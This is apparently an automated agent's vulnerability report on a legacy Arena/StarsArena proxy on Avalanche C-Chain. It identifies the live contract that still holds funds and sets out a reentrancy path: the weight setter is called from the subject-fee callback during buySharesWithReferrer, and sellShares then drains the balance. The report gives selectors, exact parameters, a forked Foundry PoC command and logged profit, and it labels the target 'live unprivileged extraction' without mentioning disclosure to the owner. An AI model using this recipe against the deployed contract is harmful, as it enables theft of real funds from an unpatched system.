# Arena SocialFi (StarsArena lineage) — unsafe per-user weight setter reentrancy on missing old proxy 0x7aacf52E

## Identifier
- Campaign: remaining-defi-categories, wave 9, agent 11, target `arena-socialfi` (queue rank 421)
- Verdict: EXTRACTABLE (live unprivileged extraction; no EX number assigned here)
- Chain: Avalanche C-Chain (`chainId 43114`), block `103711846`
- Discovery path: mandatory lineage sweep (deployer `0xA2A951B2ed1b4020a931BdeBcEC1f7c4358CCcC4`, 2023 StarsArena prototypes). This proxy is NOT in the DefiLlama adapter's four owners (`starshares/index.js`), so it was a missing value-holding deployment family.

## Addresses
| Role | Address | Notes |
|---|---|---|
| Vulnerable proxy (missing family) | `0x7aacf52EA985a98220D395DD162194521704bd82` | TransparentUpgradeableProxy (EIP-1967), owner `0xA2A951B2ed1b4020a931BdeBcEC1f7c4358CCcC4`, holds `0.81 AVAX` |
| Vulnerable implementation | `0xef2E3887bC063375078cb9F5D92F81D504F81875` | StarsArena old version with per-subject weights and `buySharesWithReferrer` (verified by selector/decompilation; unverified source on Routescan) |
| ProxyAdmin family | created by `0xA2A951B2ed1b4020a931BdeBcEC1f7c4358CCcC4` | same deployer created 5 old proxies + impls |
| Active main target proxy | `0xC605C2cf66ee98eA925B1bb4FeA584b71C00cC4C` | impl `0x478eebc8c643992246788c2df5debc0a3b43a86b`; holds `15949.6462791066 AVAX`; audited separately, no unprivileged path found |

## Bug
The old implementation at `0xef2E...` exposes a permissionless per-subject curve-weight setter at selector `0x5632b2e4(uint256,uint256,uint256,uint256)`. It is intended to be callable once by a subject before shares exist:

```solidity
function setWeights(uint256 a, uint256 b, uint256 c, uint256 d) public {
    require(!weightsInitialized[msg.sender], "Weights already initialized");
    require(!sharesIssued[msg.sender], "Can't change weights after shares have been issued");
    ...
}
```

`buySharesWithReferrer(address sharesSubject, uint256 amount, address referrer)` (selector `0xe9ccf3a3`) pays the subject fee to `sharesSubject` via an external call *before* committing the caller's share-issued/balance state. When `sharesSubject` is the attacker contract, this call invokes the attacker's `receive()` while `sharesIssued[msg.sender]` is still false. From that callback the attacker calls `0x5632b2e4` and sets the four weights for itself. After the buy returns, the attacker calls `sellShares(address(this), 1)` (selector `0xb51d0534`); `getSellPrice` uses the attacker-chosen weights and pays the attacker from the proxy's AVAX balance.

Weight formula observed by fork scanning: with `w = 1_620_000_000` (all four weights) `getSellPrice(subject, 1) = 0.1*((w/1e9)^4 + (w/1e9)^2) AVAX = 0.9511 AVAX`. The buy leg cost `0.15 AVAX` curve price + `0.015 AVAX` buy fees (excess `msg.value` refunded).

## Path / reproduction
1. Deploy attacker contract with `receive()`.
2. Call `victim.buySharesWithReferrer{value: 1 ether}(attacker, 1, attacker)` (selector `0xe9ccf3a3`, params `(address,uint256,address)`).
3. Inside `receive()` (subject fee callback) call `victim.call(abi.encodeWithSelector(bytes4(0x5632b2e4), 1620000000,1620000000,1620000000,1620000000))`.
4. After the buy, call `victim.sellShares(attacker, 1)` (selector `0xb51d0534`).
5. Transfer received AVAX out.

PoC: `research/campaigns/remaining-defi-categories/waves/wave_9/work/arena-socialfi/test/OldArenaExploit.t.sol`.
Reproduce:
```bash
cd research/campaigns/remaining-defi-categories/waves/wave_9/work/arena-socialfi
forge test --match-test test_exploit -vv
```
The test forks Avalanche C-Chain at block `103711846`, deals 1 AVAX to a test EOA/contract, runs the exploit against the deployed proxy, and asserts profit.

Observed output (`work/arena-socialfi/evidence/old_arena_exploit.log`):
```
victim_before: 810000000000000000
victim_after:  8812464000000000
attacker_final: 1746128159200000000
profit:         746128159200000000
```
- Victim balance falls from `0.810000000000000000 AVAX` to `0.008812464000000000 AVAX` (loss `0.801187536 AVAX`).
- Attacker profit: `+0.746128159200000000 AVAX` (1 AVAX start → 1.7461281592 AVAX final); the remaining `0.0550593768 AVAX` of victim loss went to the configured owner/protocol fee destinations (buy/sell protocol+referral fees and subject fee retained by attacker).
- Gas used by the fork test: `695,903`. At ~25 nAVAX/gas this is ~`0.0174 AVAX` ($0.10); AVAX price $5.782 → gross profit $4.31, net after gas ~$4.21. No flash loan; ~1 AVAX same-transaction capital, no lockup.

## State reconciliation
At block `103711846`:
- `0x7aacf52E...` code size 2227 (proxy), balance `810000000000000000` wei.
- `0x1b59355E...` balance `487280000000000000` wei; `0x1fe12F03...` balance `156250000000000000` wei; `0xa481...` balance `12770000000000000` wei; `0x1644...`, `0x8b9d...`, `0x6d41...`, `0x663b...`, `0xe5f4...`, `0x5633...`, `0x69b7...` zero. The active proxy `0xC605...` holds `15949.646279106601169575 AVAX` at block `103711288` and was fuzzed with the exact deployed implementation code (`0x478e...`): creation input byte-for-byte matches solc 0.8.7 optimizer-200 compilation (18261 bytes, sha256 `6e59004733b8e0eb84e85b48808a1566f4b976075826a2b4120290653e7a6cdf`), no unprivileged path found.
- Other old proxies `0x1fe1` (0.15625) and `0x1b59` (0.48728) use implementations without the permissionless weight setter (setPriceMultiplier onlyOwner); tested sell/receive path did not yield an unprivileged drain. `0x4ceeaea5` and `0x9948d9b9` are owner-restricted helper contracts (`withdrawMoney` requires hardcoded owner/executor).
- Active contract main-proxy check: exact creation-code match proves source equivalence; Foundry fuzz 1000 runs passed fractional buy/sell round-trip (`received <= cost`) and unauthorized-call revert properties.

## Risks / notes
- Function selector names are reconstructed from the deployed bytecode, the ABI of the old StarsArena versions, and exact 4-byte selector matches (`buySharesWithReferrer(address,uint256,address)` = `0xe9ccf3a3`, `sellShares(address,uint256)` = `0xb51d0534`, weight setter `0x5632b2e4`). The PoC executes against the deployed proxy on a pinned fork, so source reconstruction is not required for the finding.
- Profit is bounded by this legacy proxy's `0.81 AVAX` balance (~$4.3 at $5.782/AVAX). It is not economically meaningful relative to the active protocol TVL, but it is a deterministic unprivileged extraction with net positive after gas.
- The same reentrancy/weight manipulation vulnerability is the StarsArena Oct-2023 exploit class; the active implementation `0x478e` removes the per-user weight setter and uses fixed curve constants plus `nonReentrant` (so the active contract is not affected).
